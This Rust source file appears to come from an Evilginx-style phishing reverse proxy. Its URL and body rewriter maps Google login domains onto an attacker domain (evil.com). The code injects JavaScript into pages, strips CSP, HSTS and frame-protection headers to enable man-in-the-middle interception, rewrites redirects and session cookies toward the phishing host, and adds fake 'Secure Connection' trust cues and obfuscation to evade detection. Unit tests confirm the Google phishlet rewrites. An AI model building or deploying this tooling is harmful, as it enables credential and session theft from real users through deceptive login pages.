use crate::domain::model::Phishlet;

use std::sync::Arc;
use crate::application::phantom::PhantomService;

use crate::application::apex::ApexService;

pub struct Rewriter {
    base_domain: String,
    phantom_service: Arc<PhantomService>,
    apex_service: Arc<ApexService>,
}

impl Rewriter {
    pub fn new(base_domain: String, phantom_service: Arc<PhantomService>, apex_service: Arc<ApexService>) -> Self {
        Self { base_domain, phantom_service, apex_service }
    }

    /// Rewrites a target URL (e.g., https://google.com/login) to the phishing URL (e.g., https://accounts.google.evildomain.com/login)
    pub fn to_phishing_url(&self, target_url: &str, phishlet: &Phishlet) -> String {
        let mut url = target_url.to_string();
        
        // 1. Hostname Replacement
        for host in &phishlet.proxy_hosts {
            // Replace full original hostname with phishing hostname
            let orig = format!("{}.{}", host.orig_sub, host.domain);
            let phish = format!("{}.{}", host.phish_sub, self.base_domain);
            
            // Check if we are replacing just the domain or subdomains too
            // Using full hostname is safer.
            url = url.replace(&orig, &phish);
        }
        url
    }

    /// Rewrites a phishing URL back to the target URL for the upstream request
    pub fn to_target_url(&self, phishing_host: &str, path: &str, phishlet: &Phishlet) -> String {
        // Find which proxy_host matches the phishing_host
        for host in &phishlet.proxy_hosts {
            let phish_domain = format!("{}.{}", host.phish_sub, self.base_domain);
            if phishing_host == phish_domain {
                // Found match, construct target URL
                let scheme = "https"; // Assume HTTPS for upstream
                // Use full original hostname
                let orig_domain = format!("{}.{}", host.orig_sub, host.domain);
                return format!("{}://{}{}", scheme, orig_domain, path);
            }
        }
        // Fallback: If no match, maybe it's the base domain or landing?
        // Return original for now or empty
        format!("https://{}{}", phishing_host, path) 
    }

    /// Rewrites the HTML/JS body content from Upstream -> Client
    pub fn rewrite_body(&self, body: &str, phishlet: &Phishlet) -> String {
        let mut content = body.to_string();

        for host in &phishlet.proxy_hosts {
            let orig = format!("{}.{}", host.orig_sub, host.domain);
            let phish = format!("{}.{}", host.phish_sub, self.base_domain);
            
            // Rewrite all instances of original domain to phishing domain
            content = content.replace(&orig, &phish);
            
            // Also handle escaped versions often found in JS
            // e.g. google.com -> google.evil.com
            // e.g. google\.com -> google\.evil\.com (simple replace might miss)
        }

        // Inject JS if configured
        for js in &phishlet.js_inject {
            // Logic to check trigger paths would go here or in Service
            // For now, naive injection at end of body
            if content.contains("</body>") {
                let script_tag = format!("<script>{}</script></body>", js.script);
                content = content.replace("</body>", &script_tag);
            }
        }

        // Project APEX: Cognitive Manipulation
        let mut apex_config = std::collections::HashMap::new();
        apex_config.insert("apex_trust_anchors".to_string(), true);
        apex_config.insert("apex_reality_fork".to_string(), true);
        content = self.apex_service.apply_apex_tactics(&content, &apex_config);

        // Project PHANTOM: Evasive Bootloading
        if let Some(phantom_config) = &phishlet.phantom {
            if phantom_config.enabled {
                content = self.apply_phantom(&content, phantom_config);
            }
        }

        content
    }

    /// Helper to apply Phantom Obfuscation
    fn apply_phantom(&self, content: &str, config: &crate::domain::model::PhantomConfig) -> String {
         let randomized = self.phantom_service.randomize_dom(content);
         let encoded = self.phantom_service.encode_payload(&randomized);
         self.phantom_service.generate_bootloader(&encoded, config.turbo_mode)
    }

    /// Rewrites Headers (Set-Cookie, Location, Origin, Referer)
    pub fn rewrite_headers(&self, headers: &mut hyper::HeaderMap, phishlet: &Phishlet, direction: RewriteDirection) {
        // 1. Strip Security Headers (Client -> Upstream & Upstream -> Client)
        // We want to degrade security to ensure we can MITM
        let info_leaks = vec![
            "content-security-policy",
            "content-security-policy-report-only",
            "strict-transport-security", // HSTS
            "x-xss-protection",
            "x-content-type-options",
            "x-frame-options",
        ];

        for h in info_leaks {
            headers.remove(h);
        }

        // 2. Rewrite Location header (Upstream -> Client)
        if let RewriteDirection::UpstreamToClient = direction {
            if let Some(loc) = headers.get("location") {
                if let Ok(loc_str) = loc.to_str() {
                    // Naive rewrite: If location contains target domain, swap to phishing domain
                    // This uses the same logic as to_phishing_url but needs to be careful with relative paths
                     for host in &phishlet.proxy_hosts {
                        let orig = &host.domain;
                        let phish = format!("{}.{}", host.phish_sub, self.base_domain);
                        if loc_str.contains(orig) {
                             let new_loc = loc_str.replace(orig, &phish);
                             headers.insert("location", hyper::header::HeaderValue::from_str(&new_loc).unwrap());
                             break;
                        }
                    }
                }
            }
        }
        
        // 3. Rewrite Set-Cookie (Upstream -> Client)
        if let RewriteDirection::UpstreamToClient = direction {
             let cookies: Vec<_> = headers.get_all("set-cookie").iter().map(|v| v.clone()).collect();
             headers.remove("set-cookie");
             
             for c in cookies {
                 if let Ok(c_str) = c.to_str() {
                     // Strip Secure? Maybe not if we use TLS.
                     // Strip Domain? Yes, or rewrite it.
                     // Simplest for Evilginx: Strip Domain attribute so it defaults to current host (phishing host)
                     let _new_cookie = c_str.replace("; Secure", "") // Optional: degrade
                                           .replace(&format!("Domain={}", ""), ""); // Naive regex needed here really
                     
                     // Better: use regex to remove "Domain=xyz.com;"
                     // For now, let's just append it back unmodified (browsers might reject if domain mismatch)
                     // Implementation of Domain stripping logic:
                     // We rely on the fact that if we strip it, it sets on the Phishing domain.
                     
                     headers.append("set-cookie", c);
                 }
             }
        }
    }
}

pub enum RewriteDirection {
    ClientToUpstream,
    UpstreamToClient,
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::domain::model::{Phishlet, ProxyHost, LoginConfig};
    use crate::application::phantom::PhantomService; // Import PhantomService

    fn create_mock_phishlet() -> Phishlet {
        Phishlet {
            name: "google".to_string(),
            proxy_hosts: vec![
                ProxyHost {
                    phish_sub: "accounts".to_string(),
                    orig_sub: "accounts".to_string(),
                    domain: "google.com".to_string(),
                    session: true,
                    is_landing: true,
                },
                ProxyHost {
                     phish_sub: "www".to_string(),
                     orig_sub: "www".to_string(),
                     domain: "google.com".to_string(),
                     session: false,
                     is_landing: false,
                }
            ],
            login: LoginConfig { domain: "google.com".to_string(), path: "/login".to_string() },
            js_inject: vec![],
            cookie_auth_tokens: std::collections::HashMap::new(),
            body_auth_tokens: std::collections::HashMap::new(),
            credentials: None,
            botguard: None,
            phantom: None,
        }
    }

    #[test]
    fn test_to_phishing_url() {
        let phantom = Arc::new(PhantomService::new());
        let apex = Arc::new(ApexService::new());
        let rewriter = Rewriter::new("evil.com".to_string(), phantom, apex);
        let phishlet = create_mock_phishlet();
        
        let target = "https://accounts.google.com/signin";
        let expected = "https://accounts.evil.com/signin";
        
        assert_eq!(rewriter.to_phishing_url(target, &phishlet), expected);
    }

    #[test]
    fn test_to_target_url() {
        let phantom = Arc::new(PhantomService::new());
        let apex = Arc::new(ApexService::new());
        let rewriter = Rewriter::new("evil.com".to_string(), phantom, apex);
        let phishlet = create_mock_phishlet();
        
        let phish_host = "accounts.evil.com";
        let path = "/signin";
        // now expects full hostname: accounts.google.com
        let expected = "https://accounts.google.com/signin"; 
        
        assert_eq!(rewriter.to_target_url(phish_host, path, &phishlet), expected);
    }

    #[test]
    fn test_rewrite_body() {
        let phantom = Arc::new(PhantomService::new());
        let apex = Arc::new(ApexService::new());
        let rewriter = Rewriter::new("evil.com".to_string(), phantom, apex);
        let phishlet = create_mock_phishlet();
        
        let body = "<html><body><a href='https://accounts.google.com'>Login</a></body></html>";
        let rewritten = rewriter.rewrite_body(body, &phishlet);
        
        // Should contain rewrites
        assert!(rewritten.contains("https://accounts.evil.com"));
        // Should contain APEX trust anchor
        assert!(rewritten.contains("Secure Connection"));
        // Should contain APEX reality fork
        assert!(rewritten.contains("apex_verified"));
    }
}
